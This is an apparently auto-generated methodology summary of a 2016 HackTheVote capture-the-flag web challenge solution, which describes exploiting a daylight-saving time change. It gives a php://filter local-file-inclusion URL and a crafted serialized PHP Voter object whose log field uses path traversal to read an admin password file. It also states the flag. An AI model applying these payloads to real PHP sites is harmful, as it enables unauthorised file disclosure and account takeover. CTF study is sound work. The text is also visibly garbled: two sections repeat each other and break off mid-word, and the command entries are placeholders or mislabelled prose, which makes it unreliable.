# sol

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-2F8A7C238E9F4ECF`
> Repository: RPISEC/HackTheVote
> Original path: 2016/web/justInTime/sol/README.md
> Source: https://github.com/RPISEC/HackTheVote/blob/266fab23b441169435aa9fbaa8814cf33250b293/2016/web/justInTime/sol/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `lfi`
**Platform:** 2016
**Difficulty:** 

## Description

Just in Time ============= 300 point Web Andrew Fasano TL;DR; This challenge can be solved by exploiting the time change from EDT to EST that will happen on Nov 6. 1. Prior to the change, teams should be able to obtain the source code through a local-file inclusion vulnerability 1. With the source code, teams should be able to learn of the d3bug parameter on the verify page 1. Teams need to create an account and verify it with that parameter sometime in the hour between 1AM EDT and 1AM EST 1. After the time change, teams need to create a modified Voter object and sign it with the key provided previously 1. A malformed voter object can be used to lead the admin_password file which can then be used to log into the management site 1. The flag is printed in the (short) logs on the management page as the only RSA fingerprint that successfully authenticated After the time change is over (2am E

## Concept

Just in Time ============= 300 point Web Andrew Fasano TL;DR; This challenge can be solved by exploiting the time change from EDT to EST that will happen on Nov 6. 1. Prior to the change, teams should be able to obtain the source code through a local-file inclusion vulnerability 1. With the source code, teams should be able to learn of the d3bug parameter on the verify page 1. Teams need to create an account and verify it with that parameter sometime in the hour between 1AM EDT and 1AM EST 1. After the time change, teams need to create a modified Voter object and sign it with the key provided previously 1. A malformed voter object can be used to lead the admin_password file which can then be used to log into the management site 1. The flag is printed in the (short) logs on the management page as the only RSA fingerprint that successfully authenticated After the time change is over (2am E

## Objective

Reproduce the documented solution for sol and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

file, git

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```bash
/inc.php?p=php://filter/string.rot13/resource=index
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

**Expected:** base64_encode(json.dumps([Serialize(VoterObject), sign(Serialize(VoterObject), userkey), username, sign(username, private_server_key)]))

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

Documented artifact:
O:5:"Voter":6:{s:4:"name";s:6:"andrew";s:4:"addr";s:4:"addr";s:5:"affil";s:3:"dem";s:3:"zip";i:12345;s:3:"log";s:17:"../admin_password";s:8:"show_log";b:1;}

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

**Expected:** Getting the Flag
----------------
Once you have the admin password, you can log into the `management` page and view (fake) auth logs from the system. The flag is shown at the end of this file as an RSA finterprint

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

**Expected:** The flag is `FA11C0DECO11DE5L0CALE5` (Fail code collides locales)

## Source

- Repository: `RPISEC/HackTheVote`
- Path: `2016/web/justInTime/sol/README.md`
- Commit: `266fab23b441169435aa9fbaa8814cf33250b293`
- URL: https://github.com/RPISEC/HackTheVote/blob/266fab23b441169435aa9fbaa8814cf33250b293/2016/web/justInTime/sol/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
